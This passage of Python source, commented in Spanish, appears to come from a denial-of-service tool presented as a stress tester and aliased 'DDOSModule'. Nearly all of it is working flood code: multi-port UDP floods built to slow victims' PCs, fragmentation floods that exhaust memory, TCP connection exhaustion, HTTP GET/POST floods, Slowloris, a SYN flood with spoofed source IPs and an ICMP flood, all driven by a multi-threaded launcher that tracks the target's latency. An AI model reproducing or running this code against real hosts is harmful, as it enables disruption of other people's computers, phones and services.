            + b"CKAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"  # Encoded * (wildcard)
            + b"\x00"         # Null terminator
            + b"\x00\x21"    # Type: NB
            + b"\x00\x01"    # Class: IN
        )

        # SSDP M-SEARCH: fuerza procesamiento en SSDPSRV.dll (Windows) / miniupnpd
        ssdp_searches = []
        for st in ["ssdp:all", "upnp:rootdevice", "urn:schemas-upnp-org:device:Basic:1",
                    "urn:dial-multiscreen-org:service:dial:1",
                    "urn:schemas-upnp-org:device:MediaRenderer:1",
                    "urn:schemas-upnp-org:service:AVTransport:1"]:
            ssdp_searches.append(
                f'M-SEARCH * HTTP/1.1\r\nHOST: {ip_target}:1900\r\nMAN: "ssdp:discover"\r\nMX: 1\r\nST: {st}\r\n\r\n'.encode()
            )

        # LLMNR Query: fuerza procesamiento en dnscache.dll (Windows)
        llmnr_query = struct.pack("!HHHHHH", random.randint(1, 65535), 0x0000, 1, 0, 0, 0)
        llmnr_query += b"\x04WPAD\x00" + struct.pack("!HH", 1, 1)  # Query WPAD A IN

        # WSD (Web Services Discovery): fuerza procesamiento en fdphost.dll (Windows)
        wsd_probe = (
            b'<?xml version="1.0"?>'
            b'<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope"'
            b' xmlns:a="http://www.w3.org/2005/08/addressing"'
            b' xmlns:d="http://schemas.xmlsoap.org/ws/2005/04/discovery">'
            b'<s:Header><a:Action>http://schemas.xmlsoap.org/ws/2005/04/discovery/Probe</a:Action>'
            b'<a:MessageID>urn:uuid:' + os.urandom(16).hex().encode() + b'</a:MessageID>'
            b'<a:To>urn:schemas-xmlsoap-org:ws:2005:04:discovery</a:To></s:Header>'
            b'<s:Body><d:Probe/></s:Body></s:Envelope>'
        )

        # Puertos de servicios de Windows/Linux que generan procesamiento extra (ampliado)
        windows_service_ports = [
            135, 137, 138, 139, 445,         # RPC / NetBIOS / SMB
            53, 67, 68, 123, 161, 162,       # DNS / DHCP / NTP / SNMP / SNMP-trap
            500, 4500,                        # IPsec IKE / NAT-T
            1900, 5353, 5355,                 # SSDP / mDNS / LLMNR
            3389, 3702,                       # RDP / WSD
            5985, 5986, 47001,               # WinRM HTTP/HTTPS / WinRM
            1433, 3306, 5432,                 # SQL Server / MySQL / PostgreSQL
            88, 389, 636, 464,               # Kerberos / LDAP / LDAPS / kpasswd
            5060, 5061,                       # SIP (VoIP)
            514, 1514,                        # Syslog
            111, 2049,                        # portmapper / NFS
            6881, 6882, 6883,                # BitTorrent (si activo, fuerza DHT)
            8008, 8009, 8443,                # HTTP alternativo / Google Cast
            9100,                             # Impresoras (JetDirect)
        ]

        # Mapeo puerto→payload de protocolo para forzar parsing kernel específico
        protocol_payloads = {
            53: dns_query,                    # DNS resolver
            137: netbios_query,               # NetBIOS nbt.sys
            138: netbios_query,               # NetBIOS datagram
            1900: random.choice(ssdp_searches),  # SSDP
            5353: _build_mdns_query("_services._dns-sd._udp.local"),  # mDNS
            5355: llmnr_query,                # LLMNR
            3702: wsd_probe,                  # WSD
        }

        fixed_port = int(port) if (port and int(port) > 0) else 80

        # ── Pool de sockets UDP para multiplicar colas de recepción ──────
        SOCK_POOL_SIZE = 4
        socks = []
        for _ in range(SOCK_POOL_SIZE):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                try:
                    s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 524288)
                except Exception:
                    try:
                        s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 262144)
                    except Exception:
                        pass
                s.setblocking(False)
                socks.append(s)
            except Exception:
                pass
        if not socks:
            return
        sock_idx = 0  # Índice rotativo para distribuir entre sockets

        def _get_sock():
            """Devuelve el siguiente socket del pool en round-robin."""
            nonlocal sock_idx
            s = socks[sock_idx % len(socks)]
            sock_idx += 1
            return s

        # ── Funciones de ráfaga por vector (mejoradas para CPU+RAM) ───────

        def _burst_irq_storm():
            """
            Ráfaga masiva de paquetes a miles de puertos para maximizar IRQs/DPCs.
            Incluye payloads de protocolo que fuerzan parsing en capas superiores
            del kernel, multiplicando el consumo de CPU por paquete.
            """
            sent_b = 0
            sent_p = 0
            s = _get_sock()

            # Fase 1: Puertos aleatorios masivos — cada uno crea nueva entrada IRQ+conntrack
            for _ in range(80):
                dst_p = random.randint(1, 65535)
                pkt = random.choice(irq_payloads)
                try:
                    s.sendto(pkt, (ip_target, dst_p))
                    sent_b += len(pkt)
                    sent_p += 1
                except (OSError, BlockingIOError):
                    pass

            # Fase 2: Puertos de servicios con payloads de protocolo válidos
            # El kernel DEBE parsear estos paquetes en capas superiores (CPU intensivo)
            for sp in random.sample(windows_service_ports, min(18, len(windows_service_ports))):
                proto_pkt = protocol_payloads.get(sp, payload_tiny)
                try:
                    s.sendto(proto_pkt, (ip_target, sp))
                    sent_b += len(proto_pkt)
                    sent_p += 1
                except (OSError, BlockingIOError):
                    pass

            # Fase 3: DNS queries con ID rotativo (cada una fuerza nueva lookup en RAM)
            s2 = _get_sock()
            for _ in range(15):
                # Mutar Transaction ID para evitar deduplicación
                mutated_dns = struct.pack("!H", random.randint(1, 65535)) + dns_query[2:]
                try:
                    s2.sendto(mutated_dns, (ip_target, 53))
                    sent_b += len(mutated_dns)
                    sent_p += 1
                except (OSError, BlockingIOError):
                    pass

            # Fase 4: LLMNR + mDNS (fuerzan procesamiento en servicios de resolución)
            for _ in range(10):
                try:
                    s.sendto(llmnr_query, (ip_target, 5355))
                    sent_b += len(llmnr_query)
                    sent_p += 1
                except (OSError, BlockingIOError):
                    pass

            return sent_p, sent_b

        def _burst_bandwidth():
            """
            Saturación de ancho de banda + fragmentación masiva para consumir
            RAM en buffers de reensamblaje IP del kernel remoto.
            """
            sent_b = 0
            sent_p = 0
            s = _get_sock()
            target_addr = (ip_target, fixed_port)

            # Fase 1: MTU máximo al puerto fijo — llena ring buffer del NIC
            for _ in range(60):
                try:
                    s.sendto(payload_mtu, target_addr)
                    sent_b += 1472
                    sent_p += 1
                except (OSError, BlockingIOError):
                    pass

            # Fase 2: Fragmentación simple (1473B = 2 fragmentos) a puertos variados
            s2 = _get_sock()
            for _ in range(15):
                dst_p = random.randint(1024, 65535)
                try:
                    s2.sendto(payload_frag, (ip_target, dst_p))
                    sent_b += 1473
                    sent_p += 1
                except (OSError, BlockingIOError):
                    pass

            # Fase 3: Fragmentación múltiple (4000B = ~3 fragmentos) — más RAM de reensamblaje
            for _ in range(10):
                dst_p = random.randint(1024, 65535)
                try:
                    s.sendto(payload_frag_big, (ip_target, dst_p))
                    sent_b += 4000
                    sent_p += 1
                except (OSError, BlockingIOError):
                    pass

            # Fase 4: Fragmentación pesada (8000B = ~6 fragmentos) — máximo consumo de RAM
            for _ in range(8):
                dst_p = random.randint(1024, 65535)
                try:
                    s2.sendto(payload_frag_huge, (ip_target, dst_p))
                    sent_b += 8000
                    sent_p += 1
                except (OSError, BlockingIOError):
                    pass

            # Fase 5: MTU a puertos de servicios Windows (llena buffers de recepción de servicios)
            for sp in random.sample(windows_service_ports, min(10, len(windows_service_ports))):
                try:
                    s.sendto(payload_mtu, (ip_target, sp))
                    sent_b += 1472
                    sent_p += 1
                except (OSError, BlockingIOError):
                    pass

            return sent_p, sent_b

        def _burst_socket_table():
            """
            Llena la tabla conntrack/WFP con miles de entradas únicas y satura
            los buffers de recepción de servicios del kernel, consumiendo RAM.
            """
            sent_b = 0
            sent_p = 0
            s = _get_sock()

            # Fase 1: UDP a puertos secuenciales amplios (bloques grandes llenan conntrack más rápido)
            base = random.randint(1, 55000)
            for i in range(60):
                dst_p = (base + i) % 65535 + 1
                # Alternar tamaños: pequeño para velocidad, grande para consumo de RAM
                pkt = payload_large if (i % 4 == 0) else (payload_medium if (i % 3 == 0) else payload_small)
                try:
                    s.sendto(pkt, (ip_target, dst_p))
                    sent_b += len(pkt)
                    sent_p += 1
                except (OSError, BlockingIOError):
                    pass

            # Fase 2: Bombardeo masivo a servicios RPC/SMB/RDP con payloads grandes
            # Cada paquete a un servicio genera entradas conntrack + procesamiento kernel
            s2 = _get_sock()
            heavy_service_ports = [135, 137, 138, 139, 445, 3389, 5985, 88, 389, 53, 1900, 5355]
            for sp in heavy_service_ports:
                proto_pkt = protocol_payloads.get(sp, payload_large)
                for _ in range(4):
                    try:
                        s2.sendto(proto_pkt, (ip_target, sp))
                        sent_b += len(proto_pkt)
                        sent_p += 1
                    except (OSError, BlockingIOError):
                        pass

            # Fase 3: SSDP flood (cada M-SEARCH consume RAM en la cola de procesamiento)
            for ssdp_pkt in ssdp_searches:
                for _ in range(3):
                    try:
                        s.sendto(ssdp_pkt, (ip_target, 1900))
                        sent_b += len(ssdp_pkt)
                        sent_p += 1
                    except (OSError, BlockingIOError):
                        pass

            # Fase 4: Puertos aleatorios con payloads grandes para inflar receive buffers
            for _ in range(25):
                dst_p = random.randint(1, 65535)
                try:
                    s2.sendto(payload_large, (ip_target, dst_p))
                    sent_b += len(payload_large)
                    sent_p += 1
                except (OSError, BlockingIOError):
                    pass

            return sent_p, sent_b

        # ── Bucle principal del worker ───────────────────────────────────
        while is_active and is_active.is_set():
            total_pkts = 0
            total_bytes = 0
            try:
                if sub_mode == "irq_storm":
                    p, b = _burst_irq_storm()
                    total_pkts += p
                    total_bytes += b

                elif sub_mode == "bandwidth":
                    p, b = _burst_bandwidth()
                    total_pkts += p
                    total_bytes += b

                elif sub_mode == "socket_table":
                    p, b = _burst_socket_table()
                    total_pkts += p
                    total_bytes += b

                else:  # "extreme" — todos los vectores entrelazados SIN pausa intermedia
                    p1, b1 = _burst_irq_storm()
                    p2, b2 = _burst_bandwidth()
                    p3, b3 = _burst_socket_table()
                    total_pkts += p1 + p2 + p3
                    total_bytes += b1 + b2 + b3

                if total_pkts > 0:
                    with self._lock:
                        self._pkt_count += total_pkts
                        self._bytes_sent += total_bytes

                # Sleep ultra-corto: cede el scheduler sin frenar la ráfaga
                time.sleep(0.00002)

            except Exception:
                time.sleep(0.0005)

        for s in socks:
            try:
                s.close()
            except Exception:
                pass

    def _worker_udp_native(self, ip_target, port, payload_size=1400, randomize_ports=False, is_mobile=False):
        """
        Worker de ultra alta velocidad con sockets UDP nativos CPython.
        - Supera los 35.000 pkt/s con < 3% de consumo de CPU local.
        - Si randomize_ports es True, distribuye las ráfagas entre miles de puertos,
          provocando tormentas de DPC / software IRQ en el controlador de red del objetivo
          para ralentizar PCs víctimas.
        - Si randomize_ports es False, inunda directamente el puerto especificado.
        - Envío tolerante a fallos para resistir WSAECONNRESET (10054) sin abortar ráfagas.
        """
        is_active = _estado.get("stress") or _estado.get("ddos")
        fixed_port = int(port) if (port and int(port) > 0) else 80
        payload_large = os.urandom(payload_size)
        payload_small = os.urandom(64)
        batch = 30

        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 262144)
            except Exception:
                pass
        except Exception:
            return

        while is_active and is_active.is_set():
            sent_bytes = 0
            sent_pkts = 0
            try:
                if randomize_ports:
                    for i in range(batch):
                        dst_p = random.randint(1024, 65535)
                        pkt = payload_small if (is_mobile or (i % 2 == 0)) else payload_large
                        try:
                            sock.sendto(pkt, (ip_target, dst_p))
                            sent_bytes += len(pkt)
                            sent_pkts += 1
                        except OSError:
                            pass
                else:
                    target = (ip_target, fixed_port)
                    for _ in range(batch):
                        try:
                            sock.sendto(payload_large, target)
                            sent_bytes += payload_size
                            sent_pkts += 1
                        except OSError:
                            pass

                if sent_pkts > 0:
                    with self._lock:
                        self._pkt_count += sent_pkts
                        self._bytes_sent += sent_bytes

                time.sleep(0.0002)

            except Exception:
                time.sleep(0.002)

        try:
            sock.close()
        except Exception:
            pass

    def _worker_tcp_conn_flood(self, ip_target, port, is_mobile=False):
        """
        Worker de agotamiento de conexiones TCP (Socket Exhaustion).
        Realiza el 3-way handshake completo y mantiene sockets abiertos en el objetivo.
        Inmune a la mitigación por SYN Cookies al establecer conexiones válidas.
        Aplica SO_LINGER para evitar acumulación de TIME_WAIT en el host local.
        """
        is_active = _estado.get("stress") or _estado.get("ddos")
        base_port = int(port) if (port and int(port) > 0) else 80
        mobile_tcp_ports = [62078, 8008, 7000, 5000, 80, 443]
        open_sockets = []

        while is_active and is_active.is_set():
            try:
                dst_port = random.choice(mobile_tcp_ports) if (is_mobile and base_port in [0, 80]) else base_port
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                # Cerrado rápido con RST para evitar consumo de puertos efímeros locales
                try:
                    s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack('ii', 1, 0))
                except Exception:
                    pass
                s.settimeout(0.35)
                s.connect((ip_target, dst_port))
                # Enviar petición mínima para mantener el socket en el buffer del kernel remoto
                s.send(b"GET / HTTP/1.1\r\nHost: " + ip_target.encode() + b"\r\n\r\n")
                open_sockets.append(s)

                with self._lock:
                    self._pkt_count += 1
                    self._bytes_sent += 128

                # Rotación de sockets para no saturar los descriptores locales
                if len(open_sockets) > 40:
                    old_s = open_sockets.pop(0)
                    try:
                        old_s.close()
                    except Exception:
                        pass

                time.sleep(0.001)

            except Exception:
                time.sleep(0.01)

        for s in open_sockets:
            try:
                s.close()
            except Exception:
                pass

    def _worker_http(self, url, method, use_ua_rotation):
        """Worker HTTP Capa 7 verificado con adaptadores sin reintentos lentos y bypass de caché."""
        import requests
        import urllib3
        from requests.adapters import HTTPAdapter

        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
        session = requests.Session()
        # Desactivar reintentos automáticos para evitar bloqueos de varios segundos bajo estrés
        adapter = HTTPAdapter(max_retries=0, pool_connections=50, pool_maxsize=50)
        session.mount("http://", adapter)
        session.mount("https://", adapter)

        is_active = _estado.get("stress") or _estado.get("ddos")

        while is_active and is_active.is_set():
            headers = {
                "Connection": "keep-alive",
                "Accept-Encoding": "gzip, deflate"
            }
            if use_ua_rotation and self.user_agents:
                headers['User-Agent'] = random.choice(self.user_agents)

            nocache_url = f"{url}/?_rnd={random.randint(100000, 999999)}"

            try:
                if method == "HTTP GET Flood":
                    resp = session.get(nocache_url, headers=headers, timeout=(0.8, 0.8), verify=False, stream=True)
                else:
                    post_data = {
                        "token": random.randint(100000, 999999),
                        "data": os.urandom(64).hex(),
                        "action": "stress_test"
                    }
                    resp = session.post(nocache_url, headers=headers, data=post_data, timeout=(0.8, 0.8), verify=False, stream=True)

                resp.close()
                with self._lock:
                    self._pkt_count += 1
                    self._bytes_sent += 512

                time.sleep(0.001)

            except requests.exceptions.RequestException:
                # La solicitud llegó a enviarse pero el servidor la rechazó o agotó tiempo
                with self._lock:
                    self._pkt_count += 1
                    self._bytes_sent += 256
                time.sleep(0.002)
            except Exception:
                time.sleep(0.01)

        try:
            session.close()
        except Exception:
            pass

    def _worker_slowloris(self, ip_target, port, sockets_count=20, use_ua_rotation=True):
        """Worker Slowloris (Slow HTTP/HTTPS): Agotamiento de sockets de servidor web con soporte SSL/TLS."""
        is_active = _estado.get("stress") or _estado.get("ddos")
        dst_port = int(port) if (port and int(port) > 0) else 80
        is_ssl = (dst_port == 443)
        ssl_ctx = None
        if is_ssl:
            try:
                ssl_ctx = ssl.create_default_context()
                ssl_ctx.check_hostname = False
                ssl_ctx.verify_mode = ssl.CERT_NONE
            except Exception:
                ssl_ctx = None

        sockets = []

        def _new_socket():
            try:
                raw_s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                raw_s.settimeout(1.5)
                raw_s.connect((ip_target, dst_port))
                if is_ssl and ssl_ctx:
                    s = ssl_ctx.wrap_socket(raw_s, server_hostname=ip_target)
                else:
                    s = raw_s

                ua = random.choice(self.user_agents) if (use_ua_rotation and self.user_agents) else "Mozilla/5.0"
                s.send(f"GET /?{random.randint(0, 999999)} HTTP/1.1\r\n".encode("utf-8"))
                s.send(f"Host: {ip_target}\r\n".encode("utf-8"))
                s.send(f"User-Agent: {ua}\r\n".encode("utf-8"))
                s.send(b"Accept-language: en-US,en,q=0.5\r\n")
                s.send(b"Connection: keep-alive\r\n")
                return s
            except Exception:
                return None

        for _ in range(sockets_count):
            if not (is_active and is_active.is_set()):
                break
            s = _new_socket()
            if s:
                sockets.append(s)
                with self._lock:
                    self._pkt_count += 1
                    self._bytes_sent += 128

        while is_active and is_active.is_set():
            dead_sockets = []
            sent_bytes = 0
            sent_pkts = 0

            for s in list(sockets):
                try:
                    header_line = f"X-a: {random.randint(1, 50000)}\r\n".encode("utf-8")
                    s.send(header_line)
                    sent_bytes += len(header_line)
                    sent_pkts += 1
                except Exception:
                    try:
                        s.close()
                    except Exception:
                        pass
                    dead_sockets.append(s)

            for ds in dead_sockets:
                if ds in sockets:
                    sockets.remove(ds)

            if sent_pkts > 0:
                with self._lock:
                    self._pkt_count += sent_pkts
                    self._bytes_sent += sent_bytes

            while len(sockets) < sockets_count and (is_active and is_active.is_set()):
                s = _new_socket()
                if s:
                    sockets.append(s)
                    with self._lock:
                        self._pkt_count += 1
                        self._bytes_sent += 128
                else:
                    break

            # Envío periódico cada 1.5s (subdividido para rápida cancelación)
            for _ in range(15):
                if not (is_active and is_active.is_set()):
                    break
                time.sleep(0.1)

        for s in sockets:
            try:
                s.close()
            except Exception:
                pass

    def _worker_scapy_syn(self, ip_target, port):
        """Worker SYN Flood optimizado con rotación de IP origen y tolerancia a fallos en el bucle."""
        try:
            from scapy.all import IP, TCP, conf
            conf.verb = 0
            l3_sock = conf.L3socket()
        except Exception:
            return

        is_active = _estado.get("stress") or _estado.get("ddos")
        target_port = int(port) if (port and int(port) > 0) else 80
        batch = 16
        ip_parts = ip_target.split(".")
        subnet_prefix = f"{ip_parts[0]}.{ip_parts[1]}.{ip_parts[2]}." if len(ip_parts) == 4 else "192.168.1."

        while is_active and is_active.is_set():
            sent = 0
            try:
                for _ in range(batch):
                    spoofed_src = subnet_prefix + str(random.randint(2, 254))
                    pkt = IP(src=spoofed_src, dst=ip_target) / TCP(
                        sport=random.randint(1024, 65535),
                        dport=target_port,
                        flags="S",
                        seq=random.randint(0, 2**32 - 1),
                        window=random.choice([64240, 65535, 29200, 14600])
                    )
                    l3_sock.send(pkt)
                    sent += 1

                if sent > 0:
                    with self._lock:
                        self._pkt_count += sent
                        self._bytes_sent += (sent * 64)

                time.sleep(0.0005)

            except Exception:
                time.sleep(0.002)

        try:
            l3_sock.close()
        except Exception:
            pass

    def _worker_scapy_ping(self, ip_target):
        """Worker ICMP Ping Flood con identificación y secuencia variables para máxima penetración."""
        try:
            from scapy.all import IP, ICMP, Raw, conf
            conf.verb = 0
            l3_sock = conf.L3socket()
        except Exception:
            return

        is_active = _estado.get("stress") or _estado.get("ddos")
        batch = 16
        payload = b"X" * 1200

        while is_active and is_active.is_set():
            sent = 0
            try:
                for _ in range(batch):
                    pkt = IP(dst=ip_target) / ICMP(
                        id=random.randint(1, 65535),
                        seq=random.randint(1, 65535)
                    ) / Raw(load=payload)
                    l3_sock.send(pkt)
                    sent += 1

                if sent > 0:
                    with self._lock:
                        self._pkt_count += sent
                        self._bytes_sent += (sent * 1228)

                time.sleep(0.0005)

            except Exception:
                time.sleep(0.002)

        try:
            l3_sock.close()
        except Exception:
            pass

    # ── BUCLE SUPERVISOR PRINCIPAL ───────────────────────────────────────────

    def _stress_loop(self, ip_target, port, mode, threads, use_ua_rotation, write_callback, stop_callback, duration=0, target_profile="auto"):
        """Loop supervisor de la prueba de estrés multi-hilo con telemetría en tiempo real."""

        # ── PROTECCIÓN LOCAL: Bajar prioridad del hilo supervisor ──────────
        try:
            if os.name == 'nt':
                handle = ctypes.windll.kernel32.GetCurrentThread()
                ctypes.windll.kernel32.SetThreadPriority(handle, -1)  # BELOW_NORMAL
            else:
                os.nice(5)
        except Exception:
            pass

        dur_msg = f" · Temporizador: {duration}s" if duration > 0 else " · Manual (Sin límite)"
        write_callback(
            f"» {mode} → {ip_target}:{port} [{threads} Hilos solicitados{dur_msg}]\n"
            + "─" * 58 + "\n"
        )
        self.logger.log(f"[Satura] {mode} iniciado ({threads}T) → {ip_target}:{port}{dur_msg}", "warn")

        # Reiniciar métricas
        with self._lock:
            self._pkt_count = 0
            self._bytes_sent = 0
            self._start_time = time.time()
            self._last_calc_time = self._start_time
            self._last_pkt_snapshot = 0
            self._last_bytes_snapshot = 0
            self._current_pps = 0.0
            self._current_mbps = 0.0
            self._target_latency = None
            self._duration = duration
            self._target_profile = target_profile

        # 1. Iniciar monitor de latencia del objetivo en segundo plano
        threading.Thread(
            target=self._monitor_latency,
            args=(ip_target, port),
            daemon=True
        ).start()

        # 2. Desplegar los hilos de generación según el modo elegido
        workers_launched = 0
        is_target_mobile = (target_profile in ["apple", "android", "universal"]) or ("Mobile" in mode) or ("Apple" in mode) or ("Android" in mode)

        # ── VECTORES ESPECIALIZADOS PARA MÓVILES ────────────────────────────
        if mode in ["Mobile Stress — Apple iOS (iPhone / iPad / mDNS)", "Apple iOS Stress", "Apple Stress"]:
            apple_workers = max(1, min(threads, 64))
            target_port = int(port) if (port and int(port) > 0) else 5353
            for _ in range(apple_workers):
                threading.Thread(
                    target=self._worker_mobile_apple,
                    args=(ip_target, target_port),
                    daemon=True
                ).start()
            workers_launched = apple_workers

        elif mode in ["Mobile Stress — Android (Samsung / Xiaomi / SSDP)", "Android Stress"]:
            android_workers = max(1, min(threads, 64))
            target_port = int(port) if (port and int(port) > 0) else 1900
            for _ in range(android_workers):
                threading.Thread(
                    target=self._worker_mobile_android,
                    args=(ip_target, target_port),
                    daemon=True
                ).start()
            workers_launched = android_workers

        elif mode in ["Mobile Stress — Universal (iOS / Android / Radio)", "Mobile Stress (iOS / Android)", "Mobile Stress"]:
            mobile_workers = max(1, min(threads, 64))
            target_port = int(port) if (port and int(port) > 0) else 0
            for _ in range(mobile_workers):
                threading.Thread(
                    target=self._worker_mobile_universal,
                    args=(ip_target, target_port),
                    daemon=True
                ).start()
            workers_launched = mobile_workers

        # ── VECTORES WEB CAPA 7 ──────────────────────────────────────────────
        elif mode in ["HTTP GET Flood", "HTTP POST Flood"]:
            eff_port = int(port) if (port and int(port) > 0) else (443 if port == 443 else 80)
            url = f"https://{ip_target}" if eff_port == 443 else (f"http://{ip_target}" if eff_port == 80 else f"http://{ip_target}:{eff_port}")
            http_workers = max(1, min(threads, 64))
            for _ in range(http_workers):
                threading.Thread(
                    target=self._worker_http,
                    args=(url, mode, use_ua_rotation),
                    daemon=True
                ).start()
            workers_launched = http_workers

        elif mode in ["Slowloris (Slow HTTP)", "Slowloris"]:
            eff_port = int(port) if (port and int(port) > 0) else 80
            slow_workers = max(1, min(threads, 40))
            for _ in range(slow_workers):
                threading.Thread(
                    target=self._worker_slowloris,
                    args=(ip_target, eff_port, 20, use_ua_rotation),
                    daemon=True
                ).start()
            workers_launched = slow_workers

        # ── VECTORES CAPA 4 (UDP / TCP / SYN / PING) ─────────────────────────
        elif mode in [
            "UDP Multi-Port (Ralentizar PC)",
            "PC Slowdown — Tormenta IRQ / DPC",
            "PC Slowdown — Saturar Ancho de Banda",
            "PC Slowdown — Agotar Tabla Sockets",
            "PC Slowdown — Modo Extremo (Todos)",
        ]:
            # Mapeo de modo UI a sub_mode del worker
            sub_mode_map = {
                "UDP Multi-Port (Ralentizar PC)": "extreme",
                "PC Slowdown — Tormenta IRQ / DPC": "irq_storm",
                "PC Slowdown — Saturar Ancho de Banda": "bandwidth",
                "PC Slowdown — Agotar Tabla Sockets": "socket_table",
                "PC Slowdown — Modo Extremo (Todos)": "extreme",
            }
            sub = sub_mode_map.get(mode, "extreme")
            target_port = int(port) if (port and int(port) > 0) else 80
            pc_workers = max(1, min(threads, 64))
            for _ in range(pc_workers):
                threading.Thread(
                    target=self._worker_pc_slowdown,
                    args=(ip_target, target_port, sub),
                    daemon=True
                ).start()
            workers_launched = pc_workers

        elif mode == "UDP Flood":
            use_multi = (not port or int(port) <= 0)
            target_port = int(port) if (port and int(port) > 0) else 80
            udp_workers = max(1, min(threads, 64))
            for _ in range(udp_workers):
                threading.Thread(
                    target=self._worker_udp_native,
                    args=(ip_target, target_port, 1400, use_multi, is_target_mobile),
                    daemon=True
                ).start()
            workers_launched = udp_workers

        elif mode in ["TCP Connection Flood", "TCP Handshake"]:
            target_port = int(port) if (port and int(port) > 0) else 80
            tcp_workers = max(1, min(threads, 50))
            for _ in range(tcp_workers):
                threading.Thread(
                    target=self._worker_tcp_conn_flood,
                    args=(ip_target, target_port, is_target_mobile),
                    daemon=True
                ).start()
            workers_launched = tcp_workers

        elif mode == "SYN Flood":
            target_port = int(port) if (port and int(port) > 0) else 80
            try:
                from scapy.all import conf
                if hasattr(conf.neighbor, 'resolve'):
                    conf.neighbor.resolve(ip_target)
            except Exception:
                pass
            syn_workers = max(1, min(threads, 32))
            for _ in range(syn_workers):
                threading.Thread(
                    target=self._worker_scapy_syn,
                    args=(ip_target, target_port),
                    daemon=True
                ).start()
            workers_launched = syn_workers

        elif mode == "Ping Flood":
            try:
                from scapy.all import conf
                if hasattr(conf.neighbor, 'resolve'):
                    conf.neighbor.resolve(ip_target)
            except Exception:
                pass
            ping_workers = max(1, min(threads, 24))
            for _ in range(ping_workers):
                threading.Thread(
                    target=self._worker_scapy_ping,
                    args=(ip_target,),
                    daemon=True
                ).start()
            workers_launched = ping_workers

        else:
            fallback_workers = max(1, min(threads, 32))
            for _ in range(fallback_workers):
                threading.Thread(
                    target=self._worker_udp_native,
                    args=(ip_target, port, 1400, False, is_target_mobile),
                    daemon=True
                ).start()
            workers_launched = fallback_workers

        with self._lock:
            self._active_workers = workers_launched

        # 3. Bucle de supervisión y telemetría periódica
        try:
            is_active = _estado.get("stress") or _estado.get("ddos")
            while is_active and is_active.is_set():
                time.sleep(0.5)
                now = time.time()
                elapsed = now - self._start_time

                # Comprobar límite de duración automática
                if duration > 0 and elapsed >= duration:
                    write_callback(f"⏱ Tiempo límite de prueba alcanzado ({duration}s). Finalizando prueba...\n")
                    break

                dt = now - self._last_calc_time
                if dt >= 0.5:
                    with self._lock:
                        d_pkts = self._pkt_count - self._last_pkt_snapshot
                        d_bytes = self._bytes_sent - self._last_bytes_snapshot
                        self._current_pps = (d_pkts / dt) if dt > 0 else 0.0
                        self._current_mbps = ((d_bytes / (1024 * 1024)) / dt) if dt > 0 else 0.0
                        self._last_calc_time = now
                        self._last_pkt_snapshot = self._pkt_count
                        self._last_bytes_snapshot = self._bytes_sent
                        lat = self._target_latency
                        total_pkts = self._pkt_count

                    lat_str = f"{lat:.1f} ms" if lat is not None else "TIMEOUT (Objetivo saturado)"
                    write_callback(
                        f"  ↗ {total_pkts:,} req/pkts  │  ~{self._current_pps:,.0f} pkt/s  │  {self._current_mbps:.2f} MB/s  │  Latencia: {lat_str}\n"
                    )

        except Exception as e:
            write_callback(f"✗ Excepción en prueba de estrés: {e}\n")
            self.logger.log(f"[Satura] Error: {e}", "err")
        finally:
            if "stress" in _estado:
                _estado["stress"].clear()
            if "ddos" in _estado:
                _estado["ddos"].clear()

            with self._lock:
                self._active_workers = 0
                total_pkts = self._pkt_count
                total_mb = self._bytes_sent / (1024 * 1024)
                final_dur = max(0.1, time.time() - self._start_time)
                avg_pps = total_pkts / final_dur

            write_callback(
                "─" * 58 + "\n"
                f"✔ Prueba finalizada: {total_pkts:,} paquetes/solicitudes ({total_mb:.2f} MB)\n"
                f"  Rendimiento medio: {avg_pps:,.0f} pkt/s en {final_dur:.1f}s\n"
            )
            stop_callback()

# Alias de compatibilidad
DDOSModule = StressModule
